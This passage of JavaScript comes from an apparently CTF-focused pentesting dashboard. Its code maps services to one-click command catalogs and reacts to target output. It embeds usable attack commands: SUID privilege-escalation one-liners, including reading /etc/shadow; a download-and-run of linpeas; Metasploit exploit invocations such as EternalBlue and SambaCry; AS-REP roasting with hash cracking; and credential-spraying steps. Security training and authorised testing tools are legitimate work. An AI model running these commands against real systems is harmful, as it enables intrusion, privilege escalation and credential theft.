  if(port==='3306'||name.includes('mysql')) return 'mysql';
  if(port==='1433'||name.includes('ms-sql')||name.includes('mssql')) return 'mssql';
  if(port==='3389'||name.includes('rdp')||name.includes('ms-wbt')) return 'rdp';
  if(['5985','5986'].includes(port)||name.includes('winrm')||name.includes('wsman')) return 'winrm';
  if(port==='6379'||name.includes('redis')) return 'redis';
  return null;
}
function detectedKinds(){ const k=new Set(); UI.ports.forEach(p=>{ const x=portKind(p,svcName[p]); if(x)k.add(x); }); return k; }
const VIEW_KINDS={
  scanner:'*', servicios:'*', vulns:'*', privesc:'*', mapa:'*', persist:'*', tools:'*',
  exploit:['ftp','http','smb','nfs','ldap','kerb','mysql','mssql','redis'],
  shells:['http','ftp','smb'],
  osint:['http'],
  lateral:['smb','kerb','ldap','winrm','rdp','mssql'],
};
function contextActions(view){
  const want=VIEW_KINDS[view]; if(!want) return [];
  const out=[], seen=new Set();
  detectedKinds().forEach(k=>{
    if(want!=='*' && !want.includes(k)) return;
    (SVC_SUGG[k]||[]).forEach(a=>{ if(seen.has(a[1]))return; seen.add(a[1]); out.push(a); });
  });
  return out;
}
// ---- nivel (aprendizaje / avanzado) ----
UI.level = LS.getItem('hp_level') || 'aprendizaje';
function setLevel(lv){ UI.level=lv; LS.setItem('hp_level',lv);
  document.querySelectorAll('#lvl-sel .lv').forEach(b=>b.classList.toggle('on', b.dataset.lv===lv));
  const sub=$('#mode-sub'); if(sub) sub.textContent='Nivel: '+(lv==='avanzado'?'Avanzado':'Aprendizaje');
  const act=document.querySelector('#nav a.active'); if(act && act.dataset.v!=='dashboard') act.click();
}
// explicación corta por herramienta (modo aprendizaje)
const TOOL_DESC=[
  [/^ping /,'Comprueba si el host está vivo (responde).'],
  [/nmap .*-p-/,'Escanea los 65535 puertos TCP para ver cuáles están abiertos.'],
  [/nmap .*-sVC|nmap .*-sV/,'Detecta servicio y versión de cada puerto y corre scripts por defecto.'],
  [/--script vuln/,'Busca vulnerabilidades conocidas con los scripts NSE de nmap.'],
  [/gobuster|ffuf|feroxbuster/,'Fuerza bruta de rutas/directorios ocultos del servidor web.'],
  [/nikto/,'Escáner web: detecta configuraciones y fallos comunes.'],
  [/whatweb/,'Identifica tecnologías y CMS del sitio web.'],
  [/enum4linux/,'Enumera usuarios, grupos y shares vía SMB/RPC.'],
  [/smbclient .*-L/,'Lista los recursos compartidos (shares) SMB del objetivo.'],
  [/smbclient \/\//,'Se conecta a un share SMB para navegar y descargar archivos.'],
  [/smbmap/,'Muestra los shares SMB y tus permisos (lectura/escritura) en cada uno.'],
  [/showmount/,'Lista los exports NFS que comparte el objetivo.'],
  [/mount -t nfs/,'Monta el export NFS en tu Kali para leer sus archivos.'],
  [/searchsploit/,'Busca exploits públicos para el servicio/versión detectado.'],
  [/hydra/,'Fuerza bruta de credenciales contra un servicio (SSH, web…).'],
  [/sudo -l/,'Muestra qué puedes ejecutar como root con sudo (posible escalada).'],
  [/-perm -4000/,'Busca binarios SUID: corren como su dueño, posible vía a root.'],
  [/getcap/,'Lista capabilities de binarios (otra vía de escalada).'],
  [/linpeas/,'Automatiza la búsqueda de vías de escalada de privilegios.'],
  [/msfconsole/,'Abre Metasploit para usar módulos y exploits.'],
  [/sqlmap/,'Detecta y explota inyección SQL automáticamente.'],
  [/GetNPUsers/,'AS-REP Roasting: saca hashes de cuentas sin preauth de Kerberos.'],
  [/kerbrute/,'Enumera usuarios válidos del dominio vía Kerberos.'],
  [/secretsdump/,'Vuelca hashes del dominio (NTDS.DIT) si tienes privilegios.'],
  [/evil-winrm/,'Shell remota en Windows vía WinRM (con credencial o hash).'],
  [/impacket-psexec|impacket-wmiexec/,'Ejecución remota en Windows con credenciales válidas.'],
  [/bloodhound/,'Mapea el Active Directory para hallar rutas de ataque.'],
  [/nc -lvnp|rlwrap/,'Deja un listener esperando la reverse shell del objetivo.'],
  [/dev\/tcp|pty\.spawn|http\.server|ftp /,'Parte de obtener/estabilizar acceso o transferir archivos.'],
];
function explainCmd(cmd){ for(const [re,d] of TOOL_DESC){ if(re.test(cmd)) return d; } return ''; }

// ---- motor adaptativo: reacciona a la salida de la máquina ----
const SEEN_REACT=new Set();
const REACT_RULES=[
  {id:'root', re:/uid=0\(root\)|\broot@[\w.-]+:\~/, tip:'¡Acceso root! Captura la flag y documenta.', acts:[['Leer root.txt','cat /root/root.txt'],['id','id']]},
  {id:'wwwdata', re:/uid=\d+\(www-data\)|www-data@/i, tip:'Shell como www-data → ahora escala privilegios.', acts:[['sudo -l','sudo -l'],['Buscar SUID','find / -perm -4000 -type f 2>/dev/null || true'],['linpeas','wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -O /tmp/lp.sh && bash /tmp/lp.sh']]},
  {id:'usershell', re:/\buid=\d+\((?!root\b|www-data\b)\w+\)/, tip:'Shell de usuario → enumera para escalar.', acts:[['sudo -l','sudo -l'],['Buscar SUID','find / -perm -4000 -type f 2>/dev/null || true'],['Grupos','id']]},
  {id:'ftpanon', re:/Anonymous login successful|230.*[Aa]nonymous/, tip:'FTP anónimo permitido → descarga el contenido.', acts:[['Entrar anónimo','ftp {IP}'],['Descargar todo','wget -r ftp://anonymous:anonymous@{IP}/']]},
  {id:'smbshare', re:/Sharename|Disk {2,}|IPC\$/, tip:'Shares SMB visibles → conéctate a los interesantes.', acts:[['Conectar a share','smbclient //{IP}/<share> -N'],['Permisos (smbmap)','smbmap -H {IP}']]},
  {id:'nfs', re:/Export list for|\/\w+ +\*|\(everyone\)/, tip:'Export NFS detectado → móntalo para leerlo.', acts:[['Ver exports','showmount -e {IP}'],['Montar','sudo mkdir -p /mnt/nfs && sudo mount -t nfs {IP}:<ruta> /mnt/nfs']]},
  {id:'idrsa', re:/BEGIN (RSA|OPENSSH) PRIVATE KEY|id_rsa/, tip:'Clave SSH encontrada → úsala para entrar.', acts:[['Permisos','chmod 600 id_rsa'],['Conectar','ssh -i id_rsa <user>@{IP}']]},
  {id:'cve', re:/CVE-\d{4}-\d{3,}/, tip:'Se mencionó un CVE → busca su exploit.', acts:[['Buscar exploit','searchsploit <producto versión>']]},
  {id:'asrep', re:/\$krb5asrep\$|svc-admin|backup@/i, tip:'Rastro de Kerberos/AD → AS-REP roasting.', acts:[['AS-REP roast','impacket-GetNPUsers {DOM}/ -no-pass -usersfile users.txt -dc-ip {IP} -request -format hashcat'],['Crackear (hashcat)','hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt']]},
  {id:'creds', re:/'password'\s*=>|password\s*[:=]\s*\S{3,}/i, tip:'Posibles credenciales en la salida → pruébalas.', acts:[['Probar por SSH','ssh <user>@{IP}'],['Probar SMB','netexec smb {IP} -u <user> -p <pass>'],['Probar su','su root']]},
];
// GTFOBins: binarios SUID explotables y cómo (el comando se ejecuta DENTRO del shell de la víctima)
const GTFOBINS={
  'nmap':"nmap --interactive  → luego escribe: !sh",
  'find':"find . -exec /bin/sh -p \\; -quit",
  'vim':"vim -c ':!/bin/sh -p'   (o :py3 import os;os.execl('/bin/sh','sh','-p'))",
  'vi':"vi -c ':!/bin/sh -p'",
  'bash':"bash -p",
  'dash':"dash -p",
  'less':"less /etc/profile  → luego: !/bin/sh -p",
  'more':"more /etc/profile  → luego: !/bin/sh -p",
  'nano':"nano  → ^R ^X  y ejecuta: reset; sh 1>&0 2>&0",
  'awk':"awk 'BEGIN {system(\"/bin/sh\")}'",
  'python':"python -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
  'python3':"python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
  'perl':"perl -e 'use POSIX qw(setuid);setuid(0);exec \"/bin/sh\";'",
  'ruby':"ruby -e 'Process::Sys.setuid(0);exec \"/bin/sh\"'",
  'env':"env /bin/sh -p",
  'man':"man man  → luego: !/bin/sh",
  'tar':"tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
  'zip':"zip x.zip x -T -TT 'sh #'",
  'gdb':"gdb -nx -ex 'python import os;os.setuid(0)' -ex '!sh' -ex quit",
  'make':"make -s --eval=$'x:\\n\\t-/bin/sh -p'",
  'cp':"cp: sobrescribe /etc/passwd con un root sin clave, o copia archivos de root",
  'cat':"cat /etc/shadow   (leer archivos protegidos como root)",
  'base64':"base64 /etc/shadow | base64 -d   (leer archivos protegidos)",
  'php':"php -r \"pcntl_exec('/bin/sh',['-p']);\"",
  'pppd':"pppd: CVE-2020-8597 (buffer overflow en EAP). Busca el exploit (searchsploit pppd)",
  'openssl':"openssl: lee archivos de root  (openssl enc -in /etc/shadow)",
};
const SEEN_SUID=new Set();
function reactToLine(s){ if(!s) return;
  REACT_RULES.forEach(r=>{ if(SEEN_REACT.has(r.id)) return; if(r.re.test(s)){ SEEN_REACT.add(r.id); UI.liveSugg.push([r.tip,r.acts]); termLine('m','💡 '+r.tip); if(UI.ip) renderNextStep(); } });
  // SUID: si una línea es una ruta a un binario, y es explotable por GTFOBins, muéstralo
  const mm=s.trim().match(/^(\/(?:usr\/|usr\/local\/)?s?bin\/[\w.\-]+)$/);
  if(mm){ const bin=mm[1].split('/').pop(); const g=GTFOBINS[bin]||GTFOBINS[bin.split('.')[0]];
    if(g && !SEEN_SUID.has(bin)){ SEEN_SUID.add(bin); termLine('ok','💡 SUID explotable → '+bin+':  '+g); } }
}

const subCmd=c=>String(c).replace(/\{IP\}/g,UI.ip||'<IP>').replace(/\{DOM\}/g,($('#in-dom').value.trim()||'<DOM>')).replace(/\{LHOST\}/g,UI.lhost||'<LHOST>');
function runAction(raw){
  if(raw==='__analyze__'){ const b=$('#btn-analyze'); if(b)b.click(); return; }
  const s=subCmd(raw);
  if(s.includes('<IP>')){ termLine('err','Fija el objetivo (IP) arriba primero.'); return; }
  launch(s);
}
function mkBtn(label,color,border){ const b=el('<button class="btn"><i class="ti ti-player-play" style="font-size:12px;vertical-align:-1px"></i> '+esc(label)+'</button>'); b.style.color=color; b.style.borderColor=border; return b; }
function actRow(list,opts){
  opts=opts||{}; const learn = opts.forceList || UI.level==='aprendizaje';
  const row=document.createElement('div'); row.className='act-row'+(learn?' learn':'');
  list.forEach(a=>{
    const cell=document.createElement('div'); cell.className='act-cell';
    const line=document.createElement('div'); line.className='act-line';
    const b=mkBtn(a[0], opts.color||'var(--cyan)', opts.border||'var(--line)'); b.onclick=()=>{ runAction(a[1]); if(opts.focusTerm) goTerm(); };
    line.appendChild(b);
    if(opts.edit){ const e2=el('<button class="btn" title="editar antes de ejecutar"><i class="ti ti-pencil"></i></button>'); e2.style.color='var(--muted)'; e2.style.borderColor='var(--line)'; e2.style.padding='6px 8px'; e2.onclick=()=>{ cmdIn.value=subCmd(a[1]); cmdIn.focus(); }; line.appendChild(e2); }
    cell.appendChild(line);
    if(learn || opts.showDesc){ const d=a[2]||explainCmd(a[1]); if(d){ const dd=el('<span class="act-desc"></span>'); dd.textContent=d; cell.appendChild(dd); } }
    row.appendChild(cell);
  });
  return row;
}
function buildActions(v, box, opts){
  opts=opts||{};
  const base=ACTIONS[v]||[];
  // las sugerencias "según lo detectado" solo se muestran si se piden (p.ej. panel de fase),
  // para no repetir el bloque en todas las secciones.
  const ctx = opts.withContext ? contextActions(v) : [];
  if(!base.length && !ctx.length){ if(opts.emptyMsg){ const p=el('<p class="muted" style="margin-top:8px"></p>'); p.textContent=opts.emptyMsg; box.appendChild(p);} return; }
  const wrap=document.createElement('div'); wrap.className='acts';
  if(ctx.length){
    wrap.appendChild(el('<div class="sugg-h"><i class="ti ti-sparkles" style="color:var(--green)"></i> Sugerido para tu objetivo <span class="muted" style="font-weight:400">· según lo detectado</span></div>'));
    wrap.appendChild(actRow(ctx,{color:'var(--green)',border:'#1c5a3e',focusTerm:true}));
  }
  if(base.length){
    wrap.appendChild(el('<div class="sugg-h" style="margin-top:'+(ctx.length?'14px':'0')+'"><i class="ti ti-list"></i> Catálogo <span class="muted" style="font-weight:400;font-size:11px">· '+base.length+' acciones</span></div>'));
    const sb=el('<input class="cat-search" placeholder="Buscar en el catálogo (herramienta o acción)…">');
    const lb=document.createElement('div');
    const draw=(q)=>{ lb.innerHTML=''; const ql=(q||'').trim().toLowerCase();
      const fl=base.filter(a=>((a[0]+' '+a[1]+' '+(a[2]||explainCmd(a[1])||'')).toLowerCase().includes(ql)));
      if(!fl.length){ lb.appendChild(el('<p class="muted" style="font-size:11px;margin-top:6px">Sin coincidencias para «'+esc(q)+'».</p>')); return; }
      lb.appendChild(actRow(fl,{color:'var(--cyan)',border:'var(--line)',edit:true,forceList:true,showDesc:true}));
    };
    sb.addEventListener('input',()=>draw(sb.value));
    wrap.appendChild(sb); wrap.appendChild(lb); draw('');
  }
  wrap.appendChild(el('<p class="muted" style="margin-top:10px;font-size:11px">▶ ejecuta al instante · ✎ edítalo antes en la terminal · cada acción trae su explicación.</p>'));
  box.appendChild(wrap);
}
function renderActions(v){ if(v==='doctor'){ renderDoctor(); return; } buildActions(v, $('#gv-desc')); }

// ---- sesiones persistentes (guardadas en disco por el backend) ----
let _saveT=null;
function snapshot(){ return { name:UI.name, ip:UI.ip, domain:($('#in-dom')?($('#in-dom').value.trim()||null):null), ports:UI.ports, svcName:svcName, findings:UI.findings, intel:UI.intel||null, vulns:UI.vulns||[], notes:(notesTA?notesTA.value:'') }; }
function saveSession(){ if(!hasBackend()||!api().save_session) return; if(!UI.ip&&!UI.name) return; clearTimeout(_saveT); _saveT=setTimeout(()=>{ try{ api().save_session(snapshot()); }catch(e){} },500); }
function clearState(){
  UI.ports=[]; for(const k in svcName) delete svcName[k]; UI.findings=[]; UI.intel=null; UI.vulns=[];
  const sv=$('#svc'); if(sv) sv.innerHTML='<p class="muted">Sin servicios aún.</p>';
  const fi=$('#findings'); if(fi) fi.innerHTML='<p class="muted">Sin hallazgos aún — corre un escaneo.</p>';
  const a=$('#s-ports'); if(a)a.textContent='0'; const b=$('#s-ports2'); if(b)b.textContent='0 abiertos'; const c=$('#s-find'); if(c)c.textContent='0';
}
function restoreSession(p){
  if(!p) return;
  clearState();
  UI.ip=p.ip||null; UI.name=p.name||null;
  if($('#in-name'))$('#in-name').value=p.name||''; if($('#in-ip'))$('#in-ip').value=p.ip||''; if($('#in-dom'))$('#in-dom').value=p.domain||'';
  if($('#s-ip'))$('#s-ip').textContent=(p.ip||'—')+(p.domain?(' · '+p.domain):''); if($('#s-name'))$('#s-name').textContent=p.name||'—'; if($('#st-ip'))$('#st-ip').textContent=p.ip||'sin objetivo';
  (p.ports||[]).forEach(pt=>addService(String(pt), (p.svcName&&p.svcName[pt])||''));
  (p.findings||[]).forEach(f=>addFinding(f.sev,f.where,f.desc));
  UI.intel=p.intel||null; UI.vulns=p.vulns||[];
  if(notesTA) notesTA.value=p.notes||'';
  if(hasBackend()) api().get_state().then(st=>{ if(st&&st.cwd){UI.cwd=st.cwd; ps.textContent=promptStr();} });
  refreshPhases(); refreshProgress();
}
function renderSessions(){
  const box=$('#gv-desc'); box.innerHTML='<span class="muted">cargando…</span>';
  const show=list=>{
    if(!list||!list.length){ box.innerHTML='<span class="muted">Sin sesiones guardadas aún. Fija un objetivo (IP/proyecto) y se guarda solo; aquí podrás reabrirlo.</span>'; return; }
    box.innerHTML='';
    box.insertAdjacentHTML('beforeend','<p class="why">Cada objetivo que fijas se guarda en <code>~/hackpilot/&lt;proyecto&gt;/session.json</code> (puertos, hallazgos, intel, notas). Ábrelo cuando quieras continuar.</p>');
    list.forEach(s=>{ const r=el('<div class="intel-row"></div>');
      r.appendChild(el('<span style="flex:1;min-width:200px"><b>'+esc(s.name||s.ip)+'</b> <span class="muted">· '+esc(s.ip||'')+(s.domain?(' · '+esc(s.domain)):'')+' · '+s.ports+' puertos · '+s.findings+' hallazgos · '+esc(s.ts||'')+'</span></span>'));
      const b=mkBtn('Abrir','var(--green)','#1c5a3e'); b.onclick=()=>openSession(s.key); r.appendChild(b);
      box.appendChild(r);
    });
  };
  if(hasBackend()&&api().list_sessions) api().list_sessions().then(show); else show([]);
}
function openSession(key){ if(!(hasBackend()&&api().load_session)) return; api().load_session(key).then(r=>{ if(r&&r.ok&&r.session){ restoreSession(r.session); termLine('m','• sesión abierta: '+(r.session.name||r.session.ip)); goSection('dashboard'); } else termLine('err','• no se pudo abrir la sesión'); }); }
// CVEs conocidos explotables -> cómo probarlos / el camino
const CURATED={
  'CVE-2015-3306':{name:'ProFTPD 1.3.5 mod_copy (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/unix/ftp/proftpd_modcopy_exec; set RHOSTS {IP}; set SITEPATH /var/www/html; set LHOST {LHOST}; set LPORT 4444; run"'],['Buscar exploit','searchsploit proftpd 1.3.5'],['Vía manual (mod_copy)','nc {IP} 21   # luego: SITE CPFR /ruta  y  SITE CPTO /destino']]},
  'PROFTPD_MOD_COPY':{name:'ProFTPD mod_copy (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/unix/ftp/proftpd_modcopy_exec; set RHOSTS {IP}; set SITEPATH /var/www/html; set LHOST {LHOST}; set LPORT 4444; run"'],['Vía manual','nc {IP} 21   # SITE CPFR /ruta ; SITE CPTO /destino']]},
  'CVE-2017-7494':{name:'Samba is_known_pipename / SambaCry (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/linux/samba/is_known_pipename; set RHOSTS {IP}; set LHOST {LHOST}; set LPORT 4444; run"']]},
  'SAMBA_IS_KNOWN_PIPENAME':{name:'Samba is_known_pipename / SambaCry (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/linux/samba/is_known_pipename; set RHOSTS {IP}; set LHOST {LHOST}; set LPORT 4444; run"']]},
  'CVE-2007-2447':{name:'Samba usermap_script (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/multi/samba/usermap_script; set RHOSTS {IP}; set LHOST {LHOST}; set LPORT 4444; run"']]},
  'CVE-2018-16763':{name:'Fuel CMS 1.4 (RCE)',acts:[['Buscar exploit','searchsploit fuel cms 1.4']]},
  'CVE-2021-3156':{name:'sudo Baron Samedit (LPE)',acts:[['¿Versión vulnerable?','sudo --version | head -1'],['Buscar exploit','searchsploit sudo baron samedit']]},
  'CVE-2021-4034':{name:'PwnKit pkexec (LPE)',acts:[['Buscar exploit','searchsploit pwnkit']]},
  'CVE-2016-5195':{name:'Dirty COW (LPE)',acts:[['Buscar exploit','searchsploit dirty cow']]},
  'CVE-2014-6271':{name:'Shellshock (RCE)',acts:[['Buscar exploit','searchsploit shellshock']]},
  'CVE-2021-41773':{name:'Apache 2.4.49 path traversal (RCE)',acts:[['Buscar exploit','searchsploit apache 2.4.49']]},
  'CVE-2017-0144':{name:'EternalBlue MS17-010 (RCE)',acts:[['Metasploit','msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {IP}; set LHOST {LHOST}; set LPORT 4444; run"']]},
};
function vulnSev(cvss){ return cvss>=9?'crit':cvss>=7?'alto':'medio'; }
function renderVulns(){
  const box=$('#gv-desc');
  if(UI.vulns && UI.vulns.length){
    box.innerHTML='';
    box.appendChild(el('<p class="muted" style="font-size:11px;margin:0 0 10px">Priorizadas: primero las que tienen exploit público (★), luego por CVSS. La lista de <code>vulners</code> es ruidosa — enfócate en ★ y en las conocidas (botón <b>Probar</b>).</p>'));
    UI.vulns.forEach(g=>{
      const pan=el('<div class="panel" style="margin-bottom:10px"></div>');
      pan.appendChild(el('<h3><i class="ti ti-bug" style="color:var(--amber)"></i> '+esc(g.port)+'/tcp · '+esc(g.service)+' <span class="muted" style="font-weight:400;font-size:11px">('+g.count+' en total, top '+g.items.length+')</span></h3>'));
      g.items.forEach(v=>{
        const cur=CURATED[v.id];
        const row=el('<div class="vuln-row"></div>');
        row.appendChild(el('<span class="sev '+vulnSev(v.cvss)+'">'+v.cvss.toFixed(1)+'</span>'));
        row.appendChild(el('<span class="vuln-id">'+(v.exploit?'★ ':'')+esc(v.id)+(cur?(' — '+esc(cur.name)):'')+'</span>'));
        if(cur){ cur.acts.forEach(a=>{ const b=mkBtn(a[0].length>18?'Probar':a[0],'var(--green)','#1c5a3e'); b.title=a[0]; b.onclick=()=>{ runAction(a[1]); goTerm(); }; row.appendChild(b);
          const e2=el('<button class="btn" title="editar (RHOST/LHOST ya puestos) antes de ejecutar"><i class="ti ti-pencil"></i></button>'); e2.style.color='var(--muted)'; e2.style.borderColor='var(--line)'; e2.style.padding='6px 8px'; e2.onclick=()=>{ cmdIn.value=subCmd(a[1]); cmdIn.focus(); }; row.appendChild(e2); }); }
        else if(v.exploit){ const b=mkBtn('Buscar','var(--cyan)','var(--line)'); b.onclick=()=>{ runAction('searchsploit '+(ssQuery(g.service)||g.service)); goTerm(); }; row.appendChild(b); }
        pan.appendChild(row);
      });
      box.appendChild(pan);
    });
    return;
  }
  if(!UI.findings.length){ box.innerHTML='<span class="muted">Sin vulnerabilidades aún. Corre <b>nmap -sV --script vuln -oA nmap/vuln {IP}</b> (o el botón de abajo) y se llenan solas, ordenadas.</span>'; return; }
  let h='<table style="width:100%;border-collapse:collapse;font-size:12px">';
  h+='<tr style="color:var(--muted);text-align:left"><th style="padding:6px">Sev</th><th>Dónde</th><th>Servicio</th><th>CVE</th><th>CVSS</th></tr>';
  UI.findings.slice().sort((a,b)=>sevRank(a.sev)-sevRank(b.sev)).forEach(f=>{
    const cls=f.sev==='CRIT'?'crit':f.sev==='ALTO'?'alto':'medio';
    h+=`<tr style="border-top:1px solid #15202f"><td style="padding:6px"><span class="sev ${cls}">${f.sev}</span></td><td>${esc(f.where)}</td><td>${esc(f.svc||'')}</td><td>${esc(f.cve||'—')}</td><td>${f.cvss||'—'}</td></tr>`;
  });
  box.innerHTML=h+'</table>';
}
function renderServices(){
  const box=$('#gv-desc');
  if(!UI.ports.length){ box.innerHTML='<span class="muted">Sin servicios. Corre un escaneo de puertos.</span>'; return; }
  box.innerHTML=UI.ports.map(p=>`<div class="svc"><span class="dot" style="background:${SVCCOL[svcCat(p)]}"></span><span><b>${p}</b>/tcp ${esc(svcName[p]||'')}</span></div>`).join('');
}
function renderEvidence(){
  const box=$('#gv-desc');
  box.innerHTML='<span class="muted">cargando…</span>';
  const show=list=>{
    if(!list||!list.length){ box.innerHTML='<span class="muted">Sin evidencias aún. Capturas, scans de nmap y logs aparecerán aquí con su hash de integridad.</span>'; return; }
    let h='<table style="width:100%;border-collapse:collapse;font-size:12px">';
    h+='<tr style="color:var(--muted);text-align:left"><th style="padding:6px">Archivo</th><th>Tamaño</th><th>sha256</th><th>Hora</th></tr>';
    list.forEach(f=>{ h+=`<tr style="border-top:1px solid #15202f"><td style="padding:6px">${esc(f.name)}</td><td>${f.kb} KB</td><td style="font-family:monospace;color:var(--green)">${esc(f.sha256||'—')}</td><td>${esc(f.mtime||'')}</td></tr>`; });
    box.innerHTML=h+'</table>';
  };
  if(hasBackend()) api().list_evidence().then(show); else show([]);
}
function sevRank(s){ return s==='CRIT'?0:s==='ALTO'?1:s==='MEDIO'?2:3; }
function goSection(v){ const a=document.querySelector(`#nav a[data-v="${v}"]`); if(a)a.click(); }
document.querySelectorAll('[data-go]').forEach(t=>t.onclick=()=>goSection(t.dataset.go));
document.querySelectorAll('#tabs .tab').forEach(t=>t.onclick=()=>{ document.querySelectorAll('#tabs .tab').forEach(x=>x.classList.remove('active')); t.classList.add('active'); if(t.dataset.go) goSection(t.dataset.go); });
document.querySelectorAll('.termtab').forEach(t=>t.onclick=()=>{ if(t.id==='tt-clear'){ body.innerHTML=''; return; } if(t.dataset.go){ goSection(t.dataset.go); return; } document.querySelectorAll('.termtab').forEach(x=>x.classList.remove('active')); t.classList.add('active'); });
// refrescar: sysinfo + re-parsear nmap
const rbtn=document.getElementById('btn-refresh');
if(rbtn) rbtn.onclick=()=>{ if(hasBackend()){ api().sysinfo().then(p=>window.hpOn('sysinfo',p)); api().parse_nmap(false); api().get_findings().then(fs=>{(fs||[]).forEach(f=>window.hpOn('finding',f));}); } updateStatus(); termLine('m','• actualizado'); };

// ---- indicador real de estado (objetivo responde / NFS montado / sudo) ----
function renderStatus(s){
  if(!s) return;
  const on=$('#t-online'), conn=$('#st-conn'), mnt=$('#st-mounts');
  if(on){ on.style.background='transparent'; on.style.border='none'; on.style.padding='0';
    if(!s.target){ on.textContent='○ sin objetivo'; on.style.color='var(--muted)'; }
    else if(s.reachable===true){ on.textContent='● objetivo en línea'; on.style.color='var(--green)'; }
    else if(s.reachable===false){ on.textContent='● no responde'; on.style.color='var(--red)'; }
    else { on.textContent='● objetivo fijado'; on.style.color='var(--amber)'; } }
  if(conn){ if(s.reachable===true){ conn.textContent='● objetivo en línea'; conn.style.color='var(--green)'; }
    else if(s.reachable===false){ conn.textContent='● no responde'; conn.style.color='var(--red)'; }
    else { conn.textContent='● sin objetivo'; conn.style.color='var(--muted)'; } }
  if(mnt){ const parts=[]; if(s.mounts) parts.push('NFS: '+s.mounts+' montado'+(s.mounts>1?'s':'')); if(s.sudo) parts.push('sudo ✓'); mnt.textContent=parts.length?('· '+parts.join(' · ')):''; }
}
function updateStatus(){ if(hasBackend()&&api().status) api().status().then(renderStatus); }
setInterval(updateStatus, 15000);

// ---- reloj ----
let s=0; setInterval(()=>{ s++; const h=String(Math.floor(s/3600)).padStart(2,'0'),m=String(Math.floor(s%3600/60)).padStart(2,'0'),x=String(s%60).padStart(2,'0'); $('#t-clock').textContent=`${h}:${m}:${x}`; },1000);

// ---- grabar, notas, atajos ----
function toggleRecord(){ if(hasBackend()) api().toggle_record(); else { const on=!$('#rec-ind').classList.contains('hide')?false:true; $('#rec-ind').classList.toggle('hide',!on); termLine('m', on?'● (demo) grabando':'● grabación detenida'); } }
const recBtn=document.getElementById('btn-record'); if(recBtn) recBtn.onclick=toggleRecord;
const notesTA=document.getElementById('notes-ta');
function saveNotes(){ if(hasBackend()) api().save_notes(notesTA.value).then(r=>{ termLine('m', r&&r.ok?('• notas guardadas en '+r.path):'• no se pudieron guardar las notas'); }); else termLine('m','• (demo) notas guardadas'); saveSession(); }
const snBtn=document.getElementById('btn-savenotes'); if(snBtn) snBtn.onclick=saveNotes;
function loadNotes(){ if(hasBackend()) api().load_notes().then(t=>{ if(t) notesTA.value=t; }); }

document.addEventListener('keydown', e=>{
  if(!e.ctrlKey) return;
  const k=e.key.toLowerCase();
  if(k==='k'){ cmdIn.focus(); e.preventDefault(); }
  else if(k==='l'){ body.innerHTML=''; e.preventDefault(); }
  else if(k==='g'){ toggleRecord(); e.preventDefault(); }
  else if(k==='s'){ saveNotes(); e.preventDefault(); }
});

// ---- zoom (transform scale sobre .app; vw/vh para máxima compatibilidad) ----
let _zoom = parseFloat(LS.getItem('hp_zoom')) || 1;
const appEl=document.querySelector('.app');
function zlbl(){ const l=$('#z-lbl'); if(l) l.textContent=Math.round(_zoom*100)+'%'; }
function applyZoom(){
  _zoom=Math.min(2,Math.max(0.6,Math.round(_zoom*100)/100));
  if(appEl){ appEl.style.transformOrigin='0 0'; appEl.style.transform=(_zoom===1?'none':'scale('+_zoom+')'); appEl.style.width=(100/_zoom)+'vw'; appEl.style.height=(100/_zoom)+'vh'; }
  LS.setItem('hp_zoom',_zoom); zlbl();
}
function zoomBy(d){ _zoom+=d; applyZoom(); termLine('m','zoom → '+Math.round(_zoom*100)+'%'); }
applyZoom();
{ const zi=$('#z-in'),zo=$('#z-out');
  if(zi) zi.addEventListener('click',()=>zoomBy(0.1));
  if(zo) zo.addEventListener('click',()=>zoomBy(-0.1)); }

// ---- fases clicables: abren panel de acciones ejecutables de esa fase ----
const PH_SEC={recon:'scanner',enum:'servicios',exp:'exploit',post:'privesc',rep:'informes'};
const PH_NAME={recon:'Reconocimiento',enum:'Enumeración',exp:'Explotación',post:'Post-explotación',rep:'Informe'};
function openPhasePanel(ph){
  const pan=$('#phase-panel'); if(!pan) return;
  const view=PH_SEC[ph];
  if(pan.dataset.ph===ph && !pan.classList.contains('hide')){ pan.classList.add('hide'); pan.dataset.ph=''; return; }
  pan.dataset.ph=ph; pan.classList.remove('hide'); pan.innerHTML='';
  const head=el('<div class="sugg-h"><i class="ti ti-player-play" style="color:var(--cyan)"></i> '+PH_NAME[ph]+' — acciones <span class="ttl-r">abrir sección ↗</span></div>');
  head.querySelector('.ttl-r').onclick=()=>goSection(view);
  pan.appendChild(head);
  buildActions(view, pan, {withContext:true, emptyMsg:'Aún no hay nada detectado para esta fase. Fija el objetivo y pulsa Analizar; las sugerencias aparecerán aquí.'});
}
document.querySelectorAll('.flow .step').forEach(s=>{ s.style.cursor='pointer'; s.title='Ver acciones de esta fase'; s.onclick=()=>openPhasePanel(s.dataset.ph); });

// ---- redimensionar paneles (mouse events a nivel documento = máxima compatibilidad) ----
(function(){
  const root=document.documentElement.style;
  const rt=LS.getItem('hp_termh'); if(rt) root.setProperty('--termh',rt);
  const rr=LS.getItem('hp_rightw'); if(rr) root.setProperty('--rightw',rr);
  function drag(handle,move){
    if(!handle) return;
    handle.addEventListener('mousedown',e=>{
      e.preventDefault();
      const onMove=ev=>{ ev.preventDefault(); move(ev); };
      const onUp=()=>{ document.removeEventListener('mousemove',onMove,true); document.removeEventListener('mouseup',onUp,true); };
      document.addEventListener('mousemove',onMove,true);
      document.addEventListener('mouseup',onUp,true);
    });
  }
  drag($('#rsz-term'), ev=>{ let h=(window.innerHeight-ev.clientY)/_zoom-26; h=Math.min(window.innerHeight/_zoom-150,Math.max(90,h)); root.setProperty('--termh',Math.round(h)+'px'); LS.setItem('hp_termh',Math.round(h)+'px'); });
  drag($('#rsz-right'), ev=>{ let w=(window.innerWidth-ev.clientX)/_zoom; w=Math.min(560,Math.max(170,w)); root.setProperty('--rightw',Math.round(w)+'px'); LS.setItem('hp_rightw',Math.round(w)+'px'); });
})();
document.addEventListener('keydown', e=>{
